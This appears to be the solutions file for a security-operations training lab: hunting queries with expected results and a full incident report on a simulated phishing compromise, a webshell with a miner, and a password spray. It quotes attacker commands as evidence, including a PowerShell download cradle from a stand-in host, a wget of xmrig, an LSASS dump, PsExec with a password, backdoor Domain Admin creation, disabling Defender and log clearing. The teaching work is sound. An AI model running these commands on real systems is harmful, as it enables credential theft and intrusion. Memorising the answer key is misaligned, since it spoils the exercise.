# Solutions · 15 Capstone - worked incident report

Part 1 answers the tasks briefly. Part 2 is the complete report written with the template. All times are
UTC on the scenario day ("yesterday" when you generated the data). Every runnable query below is checked by
`tests/test_solutions.py`.

---

# Part 1 - task answers

## 1. Prioritise
1. **INC-A (QuillBeacon, WS-FIN-07 → SRV-FILE-01 → DC01)** first: domain admin access (stolen m.reyes
   password + new Domain Admin `svc_bkp`), finance data exfiltrated, C2 **still beaconing** at the end of the
   day, three hosts. It is the biggest and still active.
2. **INC-B (WEB-01)**: an internet-facing server with a webshell and a downloaded miner. Root on a server,
   but contained to one host, and the attacker's IP can be blocked quickly.
3. **INC-C (spray, a.okafor)**: one mailbox via legacy auth. Serious (mailbox access → internal phishing,
   BEC), but quick to contain: disable, revoke sessions, block legacy auth.

## 2. INC-A initial access and execution
```kql
EmailAttachmentInfo
| where FileName endswith ".xlsm"
| join kind=inner (EmailEvents | project NetworkMessageId, RecipientEmailAddress, DeliveryAction, DeliveryLocation, Subject, SenderIPv4) on NetworkMessageId, RecipientEmailAddress
| project Timestamp, SenderFromAddress, SenderIPv4, RecipientEmailAddress, DeliveryAction, DeliveryLocation, FileName, SHA256
```
<!-- expect: payroll-notice@meridian-freight-hr.test; 198.51.100.140; Junked; l.moreau@meridianfreight.com; f709218d3ab670365d9e7c79e7f2bd05a194150b3c5e2e44855c3ef51c89bdf0 -->

09:12:07 from `payroll-notice@meridian-freight-hr.test` (198.51.100.140, a look-alike domain), subject
"ACTION REQUIRED: Q4 Payroll Adjustment - review before Friday", attachment `Q4_Payroll_Adjustment.xlsm`.
**5 recipients**: j.harlow, p.nakamura, d.whitfield, s.ibrahim (Inbox) and l.moreau (Junk).

Only **j.harlow on WS-FIN-07** opened it (09:31:22):
```kql
DeviceProcessEvents
| where ProcessCommandLine has "Q4_Payroll_Adjustment.xlsm"
| summarize Opened = min(Timestamp) by DeviceName, AccountName, FileName
```
<!-- expect: ws-fin-07.meridian.local; j.harlow; EXCEL.EXE -->

```spl
index=sysmon Computer="WS-FIN-07*" EventID=1 (ParentImage="*\\EXCEL.EXE" OR ParentImage="*\\OUTLOOK.EXE" OR Image="*\\msteamsupd.exe")
| table _time ParentImage Image CommandLine
| sort _time
```
<!-- expect: OUTLOOK.EXE; EXCEL.EXE; cmd.exe /c powershell -nop -w hidden -enc; msteamsupd.exe; fodhelper.exe -->

Chain: `OUTLOOK.EXE → EXCEL.EXE (09:31:22) → cmd.exe /c powershell -nop -w hidden -enc ... (09:31:40) →
powershell.exe → schtasks.exe (09:31:55) and msteamsupd.exe (09:32:03)`. The `splwow64.exe` children of
EXCEL are printing (benign). Decoded command (base64 → UTF-16LE):
`IEX (New-Object Net.WebClient).DownloadString('http://files.dropzone-share.test/a.ps1')`.

## 3. INC-A persistence, C2, privilege, credentials
```kql
DeviceRegistryEvents
| where DeviceName startswith "ws-fin-07" and RegistryKey has @"CurrentVersion\Run"
| project Timestamp, InitiatingProcessFileName, RegistryKey, RegistryValueName, RegistryValueData
```
<!-- expect: TeamsUpdater; msteamsupd.exe; OneDrive -->

```kql
SecurityEvent
| where EventID == 4698
| project TimeGenerated, Computer, SubjectUserName, TaskName
```
<!-- expect: OneDriveSync Health; j.harlow -->

Persistence: Run key `HKCU\...\CurrentVersion\Run\TeamsUpdater` → `C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe`
(09:31:52; the OneDrive value is legitimate) and scheduled task `\Microsoft\Windows\OneDriveSync Health` at
logon (09:31:55). Later, the domain account `svc_bkp` (task 4).

```spl
index=sysmon EventID=3 Image="*\\msteamsupd.exe" DestinationIp=203.0.113.66
| sort 0 _time
| streamstats current=f last(_time) AS prev_time
| eval interval=_time-prev_time
| stats count avg(interval) AS avg_s stdev(interval) AS stdev_s
```
<!-- expect: 867 -->

C2: `msteamsupd.exe` → `sync.cloudmetrics-api.test` (203.0.113.66:80), HTTP POST `/api/v2/telemetry`, UA
`Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; Trident/4.0)`, **867 connections** from 09:32:05 to the
end of the day, average **60 s** with ~4 s standard deviation (10 % jitter).

```kql
DeviceProcessEvents
| where ProcessCommandLine has "MiniDump" or ProcessCommandLine has "Set-MpPreference" or FileName =~ "fodhelper.exe"
| project Timestamp, DeviceName, AccountName, ProcessIntegrityLevel, FileName, ProcessCommandLine
| order by Timestamp asc
```
<!-- expect: fodhelper.exe; Set-MpPreference -DisableRealtimeMonitoring; MiniDump 724; High -->

- **Privilege:** j.harlow was a local admin. UAC bypass at 10:10:20 (ms-settings `shell\open\command` hijack +
  `fodhelper.exe`) started a **High**-integrity copy of the implant.
- **Defences:** 10:11:40 `Set-MpPreference -DisableRealtimeMonitoring $true; Add-MpPreference -ExclusionPath C:\Users\Public`.
- **Credentials:** 10:15:03 `rundll32 comsvcs.dll, MiniDump 724 C:\Users\Public\lsass.dmp full`, a 3.2 MB upload
  to the C2 at 10:16:31, dump deleted at 10:20.
- **Why an admin password?** m.reyes (IT) RDP'd into WS-FIN-07 at 08:47:05 from WS-IT-01 (logon type 10, elevated
  token). His credentials were then cached in that workstation's LSASS for the attacker to dump.
```kql
SecurityEvent
| where EventID == 4624 and LogonType == 10
| project TimeGenerated, Computer, TargetUserName, IpAddress, WorkstationName, ElevatedToken
```
<!-- expect: m.reyes; WS-FIN-07.meridian.local; WS-IT-01 -->

## 4. INC-A lateral movement, objectives, cleanup
```kql
DeviceProcessEvents
| where ProcessVersionInfoOriginalFileName =~ "psexec.c"
| project Timestamp, DeviceName, AccountName, FolderPath, ProcessCommandLine
```
<!-- expect: C:\\Users\\Public\\pe.exe; Summer2026!; PsExec.exe -->

```kql
SecurityEvent
| where EventID in (4624, 4648) and (TargetUserName == "m.reyes" or SubjectUserName == "j.harlow")
| where EventID == 4648 or AuthenticationPackageName == "NTLM"
| project TimeGenerated, Computer, EventID, SubjectUserName, TargetUserName, LogonType, IpAddress, WorkstationName, AuthenticationPackageName
| order by TimeGenerated asc
```
<!-- expect: 4648; SRV-FILE-01.meridian.local; 10.10.20.57; NTLM -->

- **10:36:50** `pe.exe` (PsExec renamed; OriginalFileName `psexec.c`) written to `C:\Users\Public`.
- **10:38:12** `pe.exe \\SRV-FILE-01 -accepteula -u MERIDIAN\m.reyes -p Summer2026! -s cmd.exe`: 4648 on WS-FIN-07,
  4624 type 3 NTLM on SRV-FILE-01 from 10.10.20.57, ADMIN$ share, service **PSEXESVC** (7045), SYSTEM shell.
  (m.reyes' own PsExec to WS-SALES-11 at 15:20 is legitimate IT work.)

```kql
SecurityEvent
| where EventID in (4720, 4728, 1102)
| project TimeGenerated, Computer, EventID, Activity, SubjectUserName, TargetUserName, MemberName
| order by TimeGenerated asc
```
<!-- expect: svc_bkp; Domain Admins; m.reyes; 1102; SRV-FILE-01.meridian.local -->

```kql
DeviceProcessEvents
| where DeviceName startswith "srv-file-01" and InitiatingProcessFileName in~ ("cmd.exe", "net.exe", "psexesvc.exe")
| project Timestamp, AccountName, InitiatingProcessFileName, FileName, ProcessCommandLine
| order by Timestamp asc
```
<!-- expect: net user svc_bkp; rar.exe; dnsx.ps1; wevtutil -->

- **10:52:30-45** `net user svc_bkp P@ssw0rd!2026 /add /domain` and `net group "Domain Admins" svc_bkp /add /domain`
  → 4720 + 4728 on **DC01**, performed as m.reyes. Domain-level persistence.
- **11:05:10** `rar.exe a -hp1qaz@WSX -r C:\PerfLogs\q4.rar D:\Shares\Finance\*`: the Finance share, encrypted.
- **11:20:00-11:47:58** `powershell -File C:\PerfLogs\dnsx.ps1 ... -d t.exfil-dns.test -s 203.0.113.53`:
  **636** TXT queries straight to an external resolver (bypassing DC01's DNS):
```kql
DeviceEvents
| where ActionType == "DnsQueryResponse"
| extend Query = tostring(AdditionalFields.DnsQueryString)
| where Query endswith "exfil-dns.test"
| summarize Queries = count(), First = min(Timestamp), Last = max(Timestamp), Resolvers = make_set(RemoteIP) by DeviceName, InitiatingProcessFileName
```
<!-- expect: srv-file-01.meridian.local; 636; 203.0.113.53; powershell.exe -->

- **11:55:40** `wevtutil cl Security` → 1102 on SRV-FILE-01. The local log is gone, **but every event before it was
  already in the SIEMs**. That is why central logging matters.
- **13:15:02** `svc_bkp` logs on to DC01 (type 3, NTLM) from WS-FIN-07: the backdoor is used.
```kql
DeviceLogonEvents
| where AccountName in ("m.reyes", "svc_bkp") and ActionType == "LogonSuccess" and LogonType in ("Network", "RemoteInteractive")
| where isnotempty(RemoteIP) and RemoteIP != "10.10.20.11"
| project Timestamp, DeviceName, AccountName, LogonType, RemoteIP, RemoteDeviceName, IsLocalAdmin
```
<!-- expect: srv-file-01.meridian.local; dc01.meridian.local; svc_bkp; WS-FIN-07 -->

## 5. Scope INC-A
```spl
index=sysmon ((EventID=22 QueryName="*.test") OR (EventID=3 DestinationIp="203.0.113.*"))
| eval ioc=if(EventID==22, replace(QueryName, "^.*?([^.]+\.test)$", "\1"), DestinationIp)
| stats count by Computer ioc
```
<!-- expect: WS-FIN-07.meridian.local; SRV-FILE-01.meridian.local; exfil-dns.test; 203.0.113.66 -->

- Hosts that talked to attacker infrastructure: **WS-FIN-07** (C2, stager) and **SRV-FILE-01** (DNS exfil).
  **DC01** was touched by authentication (svc_bkp logon, account changes), with no implant seen.
- Other recipients did **not** open the attachment (only WS-FIN-07 has an EXCEL process with that file).
- Compromised accounts: **j.harlow** (implant ran as her), **m.reyes** (password dumped *and* exposed in a command
  line), **svc_bkp** (attacker-created Domain Admin). Treat all **cached credentials on WS-FIN-07** as exposed.
  With Domain Admin obtained, plan a **krbtgt double reset**.

## 6. INC-B (WEB-01)
```spl
index=linux sourcetype=linux_secure src=198.51.100.23
| stats count(eval(action="failure")) AS failures count(eval(action="success")) AS successes dc(user) AS users_tried by src
```
<!-- expect: 198.51.100.23; 411; 1; 7 -->

```spl
index=linux sourcetype=linux_secure process=sudo sudo_user=deploy
| table _time sudo_user run_as command
```
<!-- expect: deploy; root; /var/www/html/uploads/img.php -->

```spl
index=web (clientip=198.51.100.23 OR clientip=198.51.100.200)
| stats count min(_time) AS first max(_time) AS last values(status) AS statuses by clientip useragent
| eval first=strftime(first,"%H:%M:%S"), last=strftime(last,"%H:%M:%S")
```
<!-- expect: Nikto; 132; python-requests/2.31.0; 198.51.100.23 -->

01:10:04-01:11:09 Nikto scan from 198.51.100.200 (132 requests, 403/404) → 02:00:12-02:06:31 SSH brute force from
**198.51.100.23** (411 failures across 7 usernames) → **02:06:31 `deploy` logs in** with a password →
02:08:43 `sudo cp /tmp/img.php /var/www/html/uploads/img.php` (webshell, SHA256 `6027ee1d...ddc8c6`) →
02:15-02:30 ten commands via `img.php?c=` with `python-requests/2.31.0`: `id`, `uname -a`, `cat /etc/passwd`,
`cat /var/www/html/config.php` (credential hunting), `ps aux`, `netstat -antp`,
**`wget -q http://203.0.113.80/xmrig -O /tmp/.x`**, `chmod +x /tmp/.x`, `crontab -l`. Goal: cryptomining +
probably credential theft from config.php. Note 203.0.113.80 is **the same IP as INC-A's stager**.

## 7. INC-C (Entra ID)
```kql
SigninLogs
| where IPAddress == "198.51.100.77"
| summarize Attempts = count(), Accounts = dcount(UserPrincipalName), Successes = countif(ResultType == "0"), First = min(TimeGenerated), Last = max(TimeGenerated) by IPAddress, Country = tostring(LocationDetails.countryOrRegion), ClientAppUsed
```
<!-- expect: 198.51.100.77; NL; Authenticated SMTP; 40 -->

```kql
SigninLogs
| where IPAddress == "198.51.100.77" and ResultType == "0"
| project TimeGenerated, UserPrincipalName, AppDisplayName, ClientAppUsed, AuthenticationRequirement, UserAgent, Location
```
<!-- expect: a.okafor@meridianfreight.com; BAV2ROPC; singleFactorAuthentication; Office 365 Exchange Online -->

05:00:03-05:04:46: one password tried against **40 accounts** (36 wrong password 50126, 3 non-existent 50034)
from 198.51.100.77 (NL) over **Authenticated SMTP** (UA `BAV2ROPC` = legacy basic auth).
**a.okafor succeeded at 05:02:13**, single-factor. Legacy protocols cannot do MFA, so MFA policies that only
cover modern apps never applied. With her mailbox the attacker can read mail, send internal phishing / invoice
fraud (BEC) and set forwarding rules. Her normal sign-ins later that day came from the office (192.0.2.10) and home (GB).

## 8. Related or not?
**Assessed: likely separate actors, same day.** INC-A uses 203.0.113.0/24 (C2 .66, stager .80, resolver .53) and
targeted phishing. INC-B is opportunistic internet noise (Nikto + SSH brute force + miner) from 198.51.100.23/.200,
**but downloads its miner from 203.0.113.80, INC-A's stager server**: shared infrastructure, so don't rule out
a link. INC-C is a commodity spray from 198.51.100.77. Report the overlap as a fact and the attribution as an
assessment with *low confidence*.

## 9. Contain, eradicate, recover (summary - details in the report)
Coordinate INC-A: isolate WS-FIN-07 and SRV-FILE-01, disable svc_bkp, reset m.reyes and block the C2 **in one
window**, otherwise the attacker sees one action and uses the other access. INC-B and INC-C can go immediately.

## 10. Lessons learned (see report §8): admin RDP to workstations (no tiering/LAPS/Credential Guard); users are
local admins; legacy auth allowed without MFA; weak SSH password + password auth on an internet server; DNS
egress to the internet allowed; macros from internet email allowed; webshell-capable upload folder; detection gaps
(T1078.002, T1570, discovery) and a tuned beaconing rule.

---

# Part 2 - Incident report

# Incident Report - INC-2026-1209: Phishing-led domain compromise with data exfiltration, web server compromise and cloud account takeover

| Field | Value |
|---|---|
| Report status | Final (lab) |
| Severity | **Critical** (INC-A), High (INC-B), High (INC-C) |
| Incident category | Malware + domain compromise + data exfiltration; unauthorized access; account compromise |
| Detection source | Defender alert "Suspicious PowerShell command line" (raised 09:31:50, in Sentinel 09:33:50), Sigma/Splunk "Office Application Spawning a Shell", Wazuh 100110 |
| Date opened / closed (UTC) | day+1 08:00 / day+1 (lab) |
| Incident lead | SOC analyst (you) |
| Distribution | SOC, IR, IT operations, CISO - TLP:AMBER |

## 1. Executive summary
On the scenario day three attacks hit Meridian Freight. **(A)** A phishing email with a fake payroll
spreadsheet infected a Finance PC at 09:31. Within three hours the attacker stole an IT administrator's
password from that PC, used it to reach the Finance file server, created a hidden Domain Administrator account,
and smuggled a password-protected archive of the Finance share out of the network through DNS. The attacker
kept control until the end of the day. **(B)** Overnight, an internet attacker guessed the password of the web
server's `deploy` account, installed a webshell and downloaded a cryptominer. **(C)** At 05:00 a password-spray
attack broke into one HR mailbox (a.okafor) through an old email protocol that bypasses MFA.
**Impact:** Finance share data must be considered stolen. Domain admin rights were obtained, so the whole
Windows domain must be treated as compromised until the credential resets are done. **Status:** contained;
eradication in progress. **Decisions needed:** approve a domain-wide privileged password and krbtgt reset,
disable legacy authentication tenant-wide, and legal/privacy review of the Finance data loss.

## 2. Timeline (UTC)
| Time | Host / identity | Event | Evidence | ATT&CK |
|---|---|---|---|---|
| 01:10:04 | WEB-01 / 198.51.100.200 | Nikto scan, 132 requests | `index=web` | T1595.002 |
| 02:00:12 | WEB-01 / 198.51.100.23 | SSH brute force, 411 failures, 7 users | linux_secure, Wazuh 5763 | T1110.001 |
| 02:06:31 | WEB-01 / deploy | Successful SSH login (password) | Wazuh 40112 | T1078.003 |
| 02:08:43 | WEB-01 / deploy→root | `sudo cp` webshell `uploads/img.php` | linux_secure sudo | T1505.003 |
| 02:15-02:30 | WEB-01 | 10 webshell commands incl. `wget xmrig` from 203.0.113.80 | nginx log, Suricata 9000006, Wazuh 100210 | T1505.003, T1105 |
| 05:00:03 | Entra ID / 198.51.100.77 | Spray: 40 accounts via SMTP AUTH | SigninLogs | T1110.003 |
| 05:02:13 | a.okafor | Successful single-factor legacy sign-in | SigninLogs | T1078.004 |
| 08:47:05 | WS-FIN-07 / m.reyes | IT admin RDP (type 10) from WS-IT-01 - creds cached | 4624 | (root cause) |
| 09:12:07 | 5 Finance mailboxes | Phishing `Q4_Payroll_Adjustment.xlsm` | EmailEvents | T1566.001 |
| 09:31:22 | WS-FIN-07 / j.harlow | Attachment opened in Excel | DeviceProcessEvents | T1204.002 |
| 09:31:40 | WS-FIN-07 | Macro → `cmd /c powershell -enc` | Sysmon 1 | T1059.003, T1059.001 |
| 09:31:43-46 | WS-FIN-07 | Downloads a.ps1 + msteamsupd.exe (no User-Agent) | Zeek http/files | T1105 |
| 09:31:52-56 | WS-FIN-07 | Run key TeamsUpdater + task OneDriveSync Health | Sysmon 13, 4698 | T1547.001, T1053.005 |
| 09:32:03 | WS-FIN-07 | Implant starts; beacon every ~60 s to sync.cloudmetrics-api.test | Sysmon 3, RITA 0.994 | T1071.001 |
| 09:31:50 | WS-FIN-07 | **First alert** (Defender "Suspicious PowerShell command line"; in Sentinel at 09:33:50) | AlertInfo / SecurityAlert | - |
| 10:02:10 | WS-FIN-07 | whoami / net group "Domain Admins" / nltest / ipconfig / net view | Sysmon 1 | T1033, T1069.002, T1482, T1016, T1135 |
| 10:10:20 | WS-FIN-07 | UAC bypass via fodhelper (ms-settings) | Sysmon 13 | T1548.002 |
| 10:11:40 | WS-FIN-07 | Defender real-time protection disabled | Sysmon 1, Defender 5001 | T1685 |
| 10:15:03 | WS-FIN-07 | LSASS dump via comsvcs.dll | Sysmon 1/10/11 | T1003.001 |
| 10:16:31 | WS-FIN-07 | 3.2 MB upload to C2 (the dump) | Zeek conn | T1041 |
| 10:36:50 | WS-FIN-07 | pe.exe (PsExec) staged in C:\Users\Public | Sysmon 11 | T1570 |
| 10:38:12 | WS-FIN-07 → SRV-FILE-01 | PsExec as m.reyes (password in cmdline), PSEXESVC | 4648, 4624, 7045 | T1021.002, T1569.002, T1078.002 |
| 10:52:31 | DC01 | svc_bkp created and added to Domain Admins by m.reyes | 4720, 4728 | T1136.002, T1098 |
| 11:05:10 | SRV-FILE-01 | Finance share archived with password (q4.rar) | Sysmon 1 | T1560.001 |
| 11:20:00-11:47:58 | SRV-FILE-01 | 636 DNS TXT queries to 203.0.113.53 (exfiltration) | Sysmon 22, Zeek dns | T1048.003 |
| 11:55:40 | SRV-FILE-01 | Security log cleared | 1102 | T1685.005 |
| 13:15:02 | DC01 / svc_bkp | Backdoor account logs on from WS-FIN-07 | 4624 | T1078.002 |
| 23:58 | WS-FIN-07 | Still beaconing at end of data | Sysmon 3 | T1071.001 |

**Dwell time (INC-A):** first malicious event 09:12 (email) / 09:31:40 (execution) → first alert 09:31:50: about
10 seconds to *detect*, but nobody *responded* during the day, so the attacker had ~14 hours. **Time to contain:** at
the start of the next shift.

## 3. Scope
| Type | Affected | How confirmed | Checked, not affected |
|---|---|---|---|
| Hosts | WS-FIN-07, SRV-FILE-01, DC01 (auth only), WEB-01 | Sysmon/Defender process + network, Security logs, Linux logs | WS-FIN-02/04, WS-HR-03, WS-SALES-11, WS-IT-01: no attacker infrastructure contact, no attachment opened |
| User accounts | j.harlow, m.reyes, svc_bkp (attacker-made), deploy (WEB-01) | Process accounts, 4624/4648/4720/4728, sshd | p.nakamura, d.whitfield, s.ibrahim, l.moreau received but did not open |
| Cloud identities | a.okafor | SigninLogs success from spray IP | 36 sprayed accounts failed; 3 did not exist |
| Data | `D:\Shares\Finance\*` (archived, exfiltrated via DNS); LSASS memory of WS-FIN-07; WEB-01 `config.php` read | rar/dnsx command lines, 636 DNS queries, 3.2 MB upload | - |
| Network egress | 203.0.113.66 (C2), .80 (stager / miner), .53 (DNS) | Zeek, Suricata, RITA | - |

## 4. IOCs
| Type | Value | Context | First / last seen | Source |
|---|---|---|---|---|
| Domain | sync.cloudmetrics-api.test | QuillBeacon C2 | 09:32 / 23:58 | Sysmon 22, Zeek, TI |
| IP | 203.0.113.66 | C2 server | 09:32 / 23:58 | Zeek conn, TI |
| Domain / IP | files.dropzone-share.test / 203.0.113.80 | Stager; also served the WEB-01 miner | 09:31 (INC-A), 02:26 (INC-B) | Zeek http, nginx |
| Domain / IP | t.exfil-dns.test / 203.0.113.53 | DNS exfil channel / resolver | 11:20 / 11:47 | Sysmon 22, Zeek dns |
| URL | http://files.dropzone-share.test/a.ps1, /dl/msteamsupd.exe | Stage 2 and implant | 09:31 | Zeek http |
| SHA256 | 88a8cccf1402de2accc7ff68c028b073e5d2357421d20f83a95ce9c17a372987 | msteamsupd.exe (QuillBeacon) | 09:31 | Sysmon, Zeek files, TI, YARA |
| SHA256 | f709218d3ab670365d9e7c79e7f2bd05a194150b3c5e2e44855c3ef51c89bdf0 | Q4_Payroll_Adjustment.xlsm | 09:12 | EmailAttachmentInfo, YARA |
| SHA256 | 6027ee1dab2e7edcc58e79d6d63b3511bc4bd0639cf180633dcded6533ddc8c6 | img.php webshell | 02:08 | YARA, FIM |
| File path | C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe; C:\Users\Public\pe.exe; C:\Users\Public\lsass.dmp; C:\PerfLogs\q4.rar; C:\PerfLogs\dnsx.ps1; /var/www/html/uploads/img.php; /tmp/.x | Attacker files | | Sysmon 11, sudo log |
| Registry / task | HKCU\...\Run\TeamsUpdater; \Microsoft\Windows\OneDriveSync Health; HKCU\Software\Classes\ms-settings\Shell\Open\command | Persistence / UAC bypass | 09:31-10:10 | Sysmon 13, 4698 |
| Account | svc_bkp (Domain Admins) | Attacker-created | 10:52 | 4720/4728 |
| Email | payroll-notice@meridian-freight-hr.test (198.51.100.140) | Phishing sender | 09:12 | EmailEvents |
| IP | 198.51.100.23 / 198.51.100.200 | SSH brute force + webshell / Nikto | 01:10-02:30 | linux, nginx |
| IP | 198.51.100.77 | Password spray (NL) | 05:00-05:04 | SigninLogs |
| User agent | Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; Trident/4.0) / python-requests/2.31.0 / BAV2ROPC | C2 / webshell client / legacy auth | | Zeek, nginx, SigninLogs |

## 5. ATT&CK mapping (v20.1)
| Tactic | Technique | What happened | Detected by |
|---|---|---|---|
| Reconnaissance | T1595.002 | Nikto | Sigma, Suricata 9000007, Wazuh 100211 |
| Initial Access | T1566.001, T1078.003, T1078.004 | Phish; deploy SSH; a.okafor SMTP | Sentinel phishing rule; Wazuh 40112; Sentinel spray-success rule |
| Execution | T1204.002, T1059.003, T1059.001, T1569.002 | Macro, cmd, PowerShell, PsExec service | Sigma office/encoded/PsExec; **T1059.003 gap** |
| Persistence | T1547.001, T1053.005, T1136.002, T1098, T1505.003 | Run key, task, svc_bkp, webshell | Sigma, Wazuh 100150/100210/100220 |
| Privilege Escalation | T1548.002 | fodhelper UAC bypass | Sigma, Wazuh 100120 |
| Stealth | T1070.004, T1078.002 | dump deleted; valid domain accounts | **gaps** |
| Defense Impairment | T1685, T1685.005 | Defender off; log cleared | Sigma, Defender, Wazuh 100112/100151 |
| Credential Access | T1003.001, T1110.001, T1110.003 | LSASS dump; SSH brute force; spray | Sigma, Wazuh 100111/100130, 5763, Sentinel spray |
| Discovery | T1033, T1016, T1069.002, T1482, T1135 | whoami, ipconfig, net group, nltest, net view | Sigma (net group, nltest); **T1033/T1016/T1135 gaps** |
| Lateral Movement | T1570, T1021.002 | pe.exe staged; SMB/ADMIN$ | Sigma PsExec rules; **T1570 gap** |
| Collection | T1560.001 | rar -hp | Sigma |
| Command and Control | T1071.001, T1105 | HTTP beacon; downloads | Suricata 9000001-3, RITA, Sentinel TI + beaconing |
| Exfiltration | T1041, T1048.003 | 3.2 MB to C2; DNS tunnel | Suricata 9000009/9000004, Zeek notice, Wazuh 100141 |

## 6. Response actions
### 6.1 Containment (coordinated window for INC-A)
| Order | Action | Target | Why |
|---|---|---|---|
| 1 | Isolate (Defender "Full") | WS-FIN-07, SRV-FILE-01 | Active C2 and exfil host; keep forensic state (no reboot) |
| 2 | Disable account | svc_bkp | Attacker Domain Admin |
| 3 | Reset password (twice for krbtgt later), revoke sessions | m.reyes, j.harlow | Dumped / exposed in cmdline |
| 4 | Block at firewall + DNS sinkhole | 203.0.113.0/24, *.cloudmetrics-api.test, *.dropzone-share.test, *.exfil-dns.test | Cut C2, stager, exfil |
| 5 | Block outbound DNS except from DC01 | perimeter | Closes the DNS-tunnel path |
| INC-B | Block 198.51.100.23/.200; disable `deploy`; isolate WEB-01; snapshot disk | WEB-01 | Webshell, miner |
| INC-C | Disable a.okafor, revoke sessions, reset password; block 198.51.100.77; check inbox rules / forwarding / sent items | Entra ID / EXO | Mailbox takeover |

### 6.2 Eradication
- WS-FIN-07: remove the Run key, the scheduled task and the implant, then **reimage** (admin-level compromise).
- SRV-FILE-01: remove PSEXESVC, `C:\PerfLogs\q4.rar`, `dnsx.ps1`. Reimage or rebuild; review the Finance share ACLs.
- Domain: delete svc_bkp, review all privileged groups and recent 4720/4728 events, **reset krbtgt twice** (with
  replication time in between), reset all admin and service accounts whose credentials touched WS-FIN-07.
- WEB-01: remove `img.php` and `/tmp/.x`, check crontabs/systemd/authorized_keys, rotate secrets in `config.php`;
  rebuild from a known-good image.
- Purge the phishing email from all mailboxes (sender / SHA256).

### 6.3 Recovery
Restore from clean images, re-enable Defender with tamper protection, re-join to the network after a 48 h
watch: beacons, DNS volume, new admin logons. Monitor svc_bkp-style account creation and the IOCs for 30 days.

## 7. Root cause and contributing factors
- **Root cause (INC-A):** a macro-enabled attachment from the internet was allowed to run; the user had local
  admin rights.
- **Contributing:** domain admin credentials exposed on a workstation (admin RDP to a Finance PC, no
  tiering / Credential Guard / LAPS); Defender could be turned off by a local admin (no tamper protection);
  outbound DNS to any resolver allowed; the 09:31 alert was not triaged during the day.
- **Root cause (INC-B):** password authentication enabled on an internet-facing SSH server with a guessable
  password; `deploy` had sudo rights to write into the web root.
- **Root cause (INC-C):** legacy authentication (SMTP AUTH) enabled for users, so MFA did not apply.

## 8. Lessons learned and recommendations
| # | Finding | Recommendation | Owner | Priority |
|---|---|---|---|---|
| 1 | Admin RDP to a workstation left DA-capable creds in LSASS | Tiered admin model, PAWs, Credential Guard, LAPS; deny admin logons to workstations | IT | High |
| 2 | Users are local admins | Remove local admin; just-in-time elevation | IT | High |
| 3 | Macros from the internet ran | Block macros in files with Mark-of-the-Web; ASR rule "Block Office from creating child processes" | IT/Sec | High |
| 4 | Legacy auth bypassed MFA | Conditional Access: block legacy authentication; disable SMTP AUTH per mailbox | IAM | High |
| 5 | Weak SSH password on a public server | Key-only SSH, no password auth, fail2ban/active response, VPN or bastion for admin | Ops | High |
| 6 | DNS egress uncontrolled | Allow outbound DNS only from internal resolvers; DNS analytics | Network | Medium |
| 7 | Defender disabled without alert escalation | Tamper protection; treat "AV disabled" alerts as high priority | Sec | High |
| 8 | Detection gaps (T1570, T1078.002, discovery via `cmd /c`) and noisy beaconing rule | Add module 09/11 rules with tests; exclude signed M365 traffic from beaconing; fix SOAR auto-blocking (module 12) | SOC | Medium |
| 9 | First alert at 09:31, no response for hours | 24/7 triage or on-call paging for high-severity alerts; SLA targets | SOC lead | High |

## 9. Appendices
- **A. Queries:** all runnable queries in Part 1 of this file (each with what it proves).
- **B. Alerts:** SOAR export (`GET /api/cases`), Sentinel `SecurityIncident` / `SecurityAlert`, Wazuh `wazuh-alerts-*` level ≥ 12.
- **C. Evidence:** pcap `data/out/network/lab.pcap`, Zeek/Suricata output, decoded samples hashed in `samples/manifest.json`, YARA matches.
- **D. Glossary:** *C2* - attacker's remote control channel; *LSASS* - Windows process holding logon credentials;
  *PsExec* - admin tool to run commands on another PC; *legacy authentication* - old email login methods that
  cannot use MFA; *webshell* - a web page that runs commands on the server for whoever calls it.
